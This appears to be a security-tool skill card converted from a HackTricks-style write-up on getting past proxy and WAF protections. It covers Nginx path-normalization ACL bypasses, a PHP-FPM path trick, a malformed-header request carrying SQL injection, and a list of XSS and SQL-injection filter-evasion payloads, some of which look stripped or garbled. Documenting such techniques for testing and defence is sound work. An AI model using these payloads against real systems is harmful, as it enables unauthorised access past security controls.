---
id: challenge-proxy-waf-protections-bypass-4056c8
name: Proxy / WAF Protections Bypass
description: Techniques from this research. Nginx rule example: In order to prevent bypasses Nginx performs path normalization before checking it. However, if the backend server performs a different normalization (removing characters that nginx doesn't remove) it might be possible to bypass this defense.
category: web
triggers: [proxy waf protections bypass, sql_injection, unknown, proxy, waf, protections, bypass]
tools: [ffuf, burpsuite, file]
artifacts: [.conf, .log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-33689b88a4eb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Proxy / WAF Protections Bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-33689b88a4eb.json` (`TECH-AB51ACBE06A09DC8`)
**Source validation:** `imported`

## When to use

- Proxy / WAF Protections Bypass
- sql_injection
- Unknown

## Steps

### 1. Bypass Nginx ACL Rules with Pathname Manipulation

Techniques from this research. Nginx rule example: In order to prevent bypasses Nginx performs path normalization before checking it. However, if the backend server performs a different normalization (removing characters that nginx doesn't remove) it might be possible to bypass this defense. Documented artifact: location = /admin { deny all; } location = /admin/ { deny all; }

### 2. **PHP-FPM**

Nginx FPM configuration: Nginx is configured to block access to /admin.php but it's possible to bypass this by accessing /admin.php/index.php. Documented artifact: location = /admin.php { deny all; } location ~ \.php$ { include snippets/fastcgi-php.conf; fastcgi_pass unix:/run/php/php8.1-fpm.sock; }

### 3. Malformed Header

This research mentions that it was possible to bypass AWS WAF rules applied over HTTP headers by sending a "malformed" header that wasn't properly parsed by AWS but it was by the backend server. For example, sending the following request with a SQL injection in the header X-Query: It was possible to bypass AWS WAF because it wouldn't understand that the next line is part of the value of the header while the NODEJS server did (this was fixed). Documented artifact: GET / HTTP/1.1\r\n Host: target.com\r\n X-Query: Value\r\n \t' or '1'='1' -- \r\n Connection: close\r\n \r\n

### 4. Regex Bypasses

Different techniques can be used to bypass the regex filters on the firewalls. Examples include alternating case, adding line breaks, and encoding payloads. Resources for the various bypasses can be found at PayloadsAllTheThings and OWASP. The examples below were pulled from this article.

```bash
alert(XSS) #changing the case of the tag
alert(XSS) #prepending an additional "alert(XSS) // #removing the closing tag
alert`XSS` #using backticks instead of parenetheses
java%0ascript:alert(1) #using encoded newline characters
.classname{background-image:url("javascript:alert(XSS)");} #uncommon tags
 #bypass space filter by using / where a space is expected
xss #extra characters
Function("ale"+"rt(1)")(); #using uncommon functions besides alert, console.log, and prompt
javascript:74163166147401571561541571411447514115414516216450615176 #octal encoding
 #unicode encoding
/?id=1+un/**/ion+sel/**/ect+1,2,3-- #using comments in SQL query to break up statement
new Function`alt\`6\``; #using backticks instead of parentheses
data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+ #base64 encoding the javascript
%26%2397;lert(1) #using HTML encoding
 #Using Line Feed (LF) line breaks
 # use any chars that aren't letters, numbers, or encapsulation chars between event handler and equal sign (only works on Gecko engine)
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
